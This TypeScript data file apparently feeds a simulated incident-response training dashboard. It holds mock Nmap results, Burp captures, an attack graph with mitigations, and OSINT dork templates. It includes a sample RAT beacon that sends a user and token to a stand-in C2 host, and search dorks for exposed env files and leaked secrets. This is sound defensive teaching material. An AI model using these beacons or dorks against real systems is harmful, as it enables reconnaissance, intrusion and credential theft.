export interface NmapPort {
  port: string;
  proto: string;
  state: 'open' | 'filtered' | 'closed';
  service: string;
  version: string;
  cvss: number;
  risk: 'CRITICAL' | 'HIGH' | 'MEDIUM' | 'LOW';
  note: string;
}

export interface NmapTargetPreset {
  id: string;
  label: string;
  target: string;
  os: string;
  latency: string;
  command: string;
  ports: NmapPort[];
}

export const NMAP_PRESETS: NmapTargetPreset[] = [
  {
    id: 'fin-wks',
    label: 'FIN-WKS-042 (Compromised)',
    target: '10.14.22.105',
    os: 'Windows 11 Enterprise 23H2 (96%)',
    latency: '0.0021s',
    command: 'nmap -sS -sV -O -Pn --top-ports 1000 10.14.22.105',
    ports: [
      { port: '135', proto: 'tcp', state: 'open', service: 'msrpc', version: 'Microsoft Windows RPC', cvss: 3.7, risk: 'LOW', note: 'Standard Windows RPC endpoint mapper' },
      { port: '445', proto: 'tcp', state: 'open', service: 'microsoft-ds', version: 'SMBv3.1.1', cvss: 7.5, risk: 'HIGH', note: 'Should be segmented between workstations to block lateral spread' },
      { port: '3389', proto: 'tcp', state: 'filtered', service: 'ms-wbt-server', version: 'RDP (FW restricted)', cvss: 0, risk: 'LOW', note: 'Filtered by host firewall policy' },
      { port: '5985', proto: 'tcp', state: 'open', service: 'wsman', version: 'WinRM HTTP', cvss: 6.4, risk: 'MEDIUM', note: 'Unencrypted WinRM listener — disable if unused or enforce HTTPS/5986' },
      { port: '4443', proto: 'tcp', state: 'open', service: 'ssl/unknown', version: 'DarkLedger-RAT Beacon (outbound)', cvss: 9.8, risk: 'CRITICAL', note: 'Active reverse C2 session owned by svch0st_upd.exe (PID 4812)' },
    ],
  },
  {
    id: 'dc-01',
    label: 'DC-01 (Domain Controller)',
    target: '10.14.22.14',
    os: 'Windows Server 2022 Datacenter (98%)',
    latency: '0.0014s',
    command: 'nmap -sV -sC -p 53,88,389,445,636,3389 10.14.22.14',
    ports: [
      { port: '53', proto: 'tcp', state: 'open', service: 'domain', version: 'Microsoft DNS', cvss: 2.0, risk: 'LOW', note: 'Internal DNS resolver — inspect query logs for C2 domains' },
      { port: '88', proto: 'tcp', state: 'open', service: 'kerberos-sec', version: 'Active Directory Kerberos', cvss: 4.3, risk: 'LOW', note: 'Monitor for Kerberoasting / anomalous TGS requests' },
      { port: '389', proto: 'tcp', state: 'open', service: 'ldap', version: 'AD LDAP (Cleartext allowed)', cvss: 7.1, risk: 'HIGH', note: 'Gap: enforce LDAP signing & LDAPS (636) only' },
      { port: '445', proto: 'tcp', state: 'open', service: 'microsoft-ds', version: 'SMBv3 Signing Optional', cvss: 7.8, risk: 'HIGH', note: 'Gap: enforce SMB signing to prevent relay attacks' },
      { port: '636', proto: 'tcp', state: 'open', service: 'ldapssl', version: 'LDAPS TLS 1.3', cvss: 0, risk: 'LOW', note: 'Encrypted directory service — healthy' },
    ],
  },
  {
    id: 'c2-sim',
    label: '198.51.100.42 (Sim C2 Relay)',
    target: '198.51.100.42',
    os: 'Linux 6.x (hardened VPS, 91%)',
    latency: '0.0382s',
    command: 'nmap -sV --script ssl-cert -p 22,80,443,4443,6667 198.51.100.42',
    ports: [
      { port: '22', proto: 'tcp', state: 'filtered', service: 'ssh', version: 'Drop policy', cvss: 0, risk: 'LOW', note: 'Operator SSH restricted by source IP' },
      { port: '4443', proto: 'tcp', state: 'open', service: 'ssl/https-alt', version: 'Quasar/DarkLedger Self-Signed', cvss: 9.8, risk: 'CRITICAL', note: 'Cert CN=sync-edge.cobalt-relay.example | Issued 4 days ago' },
      { port: '6667', proto: 'tcp', state: 'closed', service: 'irc', version: 'Legacy fallback', cvss: 0, risk: 'LOW', note: 'Blocked by FW-EDGE-01 (caused false containment signal)' },
    ],
  },
];

export interface BurpRequest {
  id: string;
  label: string;
  method: string;
  host: string;
  path: string;
  status: number;
  risk: 'CRITICAL' | 'HIGH' | 'MEDIUM' | 'LOW';
  rawRequest: string;
  rawResponse: string;
  findings: Array<{ name: string; sev: 'CRITICAL' | 'HIGH' | 'MEDIUM' | 'LOW'; detail: string; fix: string }>;
}

export const BURP_REQUESTS: BurpRequest[] = [
  {
    id: 'burp-1',
    label: 'POST /api/v2/beacon (C2 Exfil)',
    method: 'POST',
    host: 'sync-edge.cobalt-relay.example:4443',
    path: '/api/v2/beacon',
    status: 200,
    risk: 'CRITICAL',
    rawRequest: `POST /api/v2/beacon HTTP/1.1
Host: sync-edge.cobalt-relay.example:4443
User-Agent: Mozilla/5.0 (compatible; TelemetryShim/2.1)
Content-Type: application/json
X-Agent-Id: FIN-WKS-042
X-PID: 4812

{"op":"HEARTBEAT","user":"m.patel","persist":"WinTelemetrySync","token_b64":"c3luYy1lZGdlLmNvYmFsdC1yZWxheS5leGFtcGxl"}`,
    rawResponse: `HTTP/1.1 200 OK
Server: edge-relay/1.4
Content-Type: application/json
X-Frame-Options: (missing)

{"ack":true,"sleep_ms":45000,"next_task":"WAIT_IDLE"}`,
    findings: [
      { name: 'Unauthorized C2 Channel', sev: 'CRITICAL', detail: 'Active outbound JSON heartbeat to 4-day-old relay domain on TCP/4443.', fix: 'Block 198.51.100.42 & sync-edge.cobalt-relay.example at FW/DNS sinkhole.' },
      { name: 'Base64 Token in Body', sev: 'HIGH', detail: 'Encoded telemetry field carries C2 hostname to evade keyword filters.', fix: 'Inspect decoded payloads via proxy DLP / SIEM Python parser.' },
    ],
  },
  {
    id: 'burp-2',
    label: 'GET /api/users?search= (Corp Portal Lab)',
    method: 'GET',
    host: 'portal.corp.example',
    path: '/api/users?search=patel',
    status: 200,
    risk: 'HIGH',
    rawRequest: `GET /api/users?search=patel HTTP/1.1
Host: portal.corp.example
Cookie: session=abc912; (no HttpOnly/Secure flags)
Origin: https://untrusted-site.example`,
    rawResponse: `HTTP/1.1 200 OK
Content-Type: application/json
Access-Control-Allow-Origin: *
Server: nginx/1.18.0
(Missing Content-Security-Policy & Strict-Transport-Security)

{"users":[{"id":42,"name":"m.patel","role":"finance_analyst"}]}`,
    findings: [
      { name: 'Wildcard CORS Header', sev: 'HIGH', detail: 'Access-Control-Allow-Origin: * exposes internal API responses to any origin.', fix: 'Restrict CORS to exact trusted corporate origins.' },
      { name: 'Missing Security Headers', sev: 'MEDIUM', detail: 'CSP, HSTS, X-Content-Type-Options absent from response.', fix: 'Add strict CSP, HSTS (max-age=31536000), and nosniff headers.' },
      { name: 'Weak Cookie Flags', sev: 'MEDIUM', detail: 'Session cookie lacks HttpOnly, Secure, and SameSite=Lax/Strict.', fix: 'Set Secure; HttpOnly; SameSite=Lax on all auth cookies.' },
    ],
  },
];

export interface GraphNode {
  id: string;
  label: string;
  sub: string;
  x: number;
  y: number;
  type: 'entry' | 'host' | 'process' | 'persist' | 'c2' | 'impact' | 'fix';
  risk: 'CRITICAL' | 'HIGH' | 'MEDIUM' | 'CONTROL';
  detail: string;
  mitigation: string;
}

export interface GraphEdge {
  from: string;
  to: string;
  label: string;
  chokePoint?: boolean;
}

export const EXPOSURE_NODES: GraphNode[] = [
  { id: 'lnk', label: 'LNK Phish', sub: 'Q3_Invoice.pdf.lnk', x: 75, y: 155, type: 'entry', risk: 'HIGH', detail: 'Double-extension shortcut delivered via email bypassing gateway.', mitigation: 'Block .lnk/.iso/.docm inside email archives & enforce ASR.' },
  { id: 'ps', label: 'PowerShell -Enc', sub: 'PID 3904', x: 235, y: 155, type: 'process', risk: 'HIGH', detail: 'Hidden encoded download cradle pulling stage.ps1 from 203.0.113.77:8443.', mitigation: 'Enable PowerShell Script Block Logging (4104) & Constrained Language Mode.' },
  { id: 'host', label: 'FIN-WKS-042', sub: '10.14.22.105', x: 405, y: 155, type: 'host', risk: 'CRITICAL', detail: 'Compromised Windows 11 workstation hosting active RAT.', mitigation: 'Isolate endpoint immediately via EDR network quarantine.' },
  { id: 'rat', label: 'svch0st_upd.exe', sub: 'PID 4812 (RAT)', x: 585, y: 80, type: 'process', risk: 'CRITICAL', detail: 'Unsigned Quasar-style implant masquerading as svchost.exe.', mitigation: 'Kill PID 4812, capture RAM dump, deploy YARA block rule.' },
  { id: 'run', label: 'HKCU Run Key', sub: 'WinTelemetrySync', x: 585, y: 235, type: 'persist', risk: 'HIGH', detail: 'Registry autorun key ensures reboot survival + backup scheduled task.', mitigation: 'Remove Run key & \\EdgeSync\\TelemetryTask scheduled task.' },
  { id: 'c2', label: 'C2 Relay :4443', sub: 'sync-edge.cobalt-relay.example', x: 790, y: 70, type: 'c2', risk: 'CRITICAL', detail: 'TCP/4443 reverse beacon to 198.51.100.42 (XOR 0x5A config).', mitigation: 'Sinkhole domain + block egress TCP/4443 & 203.0.113.77.' },
  { id: 'cloud', label: 'M365 OAuth', sub: '42 Finance Files', x: 790, y: 170, type: 'impact', risk: 'CRITICAL', detail: '14-min cloud audit lag masked token theft & SharePoint bulk download.', mitigation: 'Revoke all refresh tokens for m.patel & enforce Conditional Access.' },
  { id: 'dc', label: 'DC-01 (SMB 445)', sub: '10.14.22.14', x: 790, y: 270, type: 'impact', risk: 'HIGH', detail: 'Lateral movement probe targeting AD SMB/LDAP without signing enforced.', mitigation: 'Enable SMB/LDAP signing & isolate workstation VLAN.' },
];

export const EXPOSURE_EDGES: GraphEdge[] = [
  { from: 'lnk', to: 'ps', label: 'spawns' },
  { from: 'ps', to: 'host', label: 'drops loader', chokePoint: true },
  { from: 'host', to: 'rat', label: 'executes' },
  { from: 'host', to: 'run', label: 'persists' },
  { from: 'run', to: 'rat', label: 're-launches' },
  { from: 'rat', to: 'c2', label: 'TCP/4443 beacon', chokePoint: true },
  { from: 'rat', to: 'cloud', label: 'steals OAuth' },
  { from: 'rat', to: 'dc', label: 'SMB/445 probe' },
];

export const OSINT_DORKS = [
  {
    id: 'd1',
    engine: 'Google',
    title: 'Exposed Config / Env / Logs',
    template: (d: string) => `site:${d} (ext:env OR ext:log OR ext:bak OR ext:sql OR intitle:"index of")`,
    why: 'Surfaces accidentally indexed environment files, SQL dumps, or directory listings on your authorized domain.',
  },
  {
    id: 'd2',
    engine: 'Google',
    title: 'Login Portals & Admin Panels',
    template: (d: string) => `site:${d} (inurl:admin OR inurl:login OR inurl:dashboard OR inurl:swagger)`,
    why: 'Identifies forgotten staging admin interfaces & API docs exposed to the public internet.',
  },
  {
    id: 'd3',
    engine: 'Shodan',
    title: 'Exposed Services & Self-Signed Certs',
    template: (d: string) => `ssl.cert.subject.cn:"${d}" OR hostname:"${d}"`,
    why: 'Passively discovers open ports, banners, and newly issued certs without sending packets to the target.',
  },
  {
    id: 'd4',
    engine: 'crt.sh',
    title: 'Certificate Transparency Subdomains',
    template: (d: string) => `https://crt.sh/?q=%25.${encodeURIComponent(d)}&output=json`,
    why: 'Enumerates historical & live subdomains from public CT logs completely passively.',
  },
  {
    id: 'd5',
    engine: 'GitHub',
    title: 'Org-Scoped Secret Exposure Check',
    template: (d: string) => `"${d}" ("API_KEY" OR "SECRET" OR "BEGIN PRIVATE KEY" OR "password")`,
    why: 'Checks public repositories for accidentally leaked credentials tied to your organization.',
  },
  {
    id: 'd6',
    engine: 'Censys',
    title: 'Non-Standard C2 / Alt-HTTPS Ports',
    template: (d: string) => `services.tls.certificates.leaf_data.names: "${d}" and services.port: {4443, 8443, 8080}`,
    why: 'Spots shadow HTTPS services or relays running outside standard 443.',
  },
];
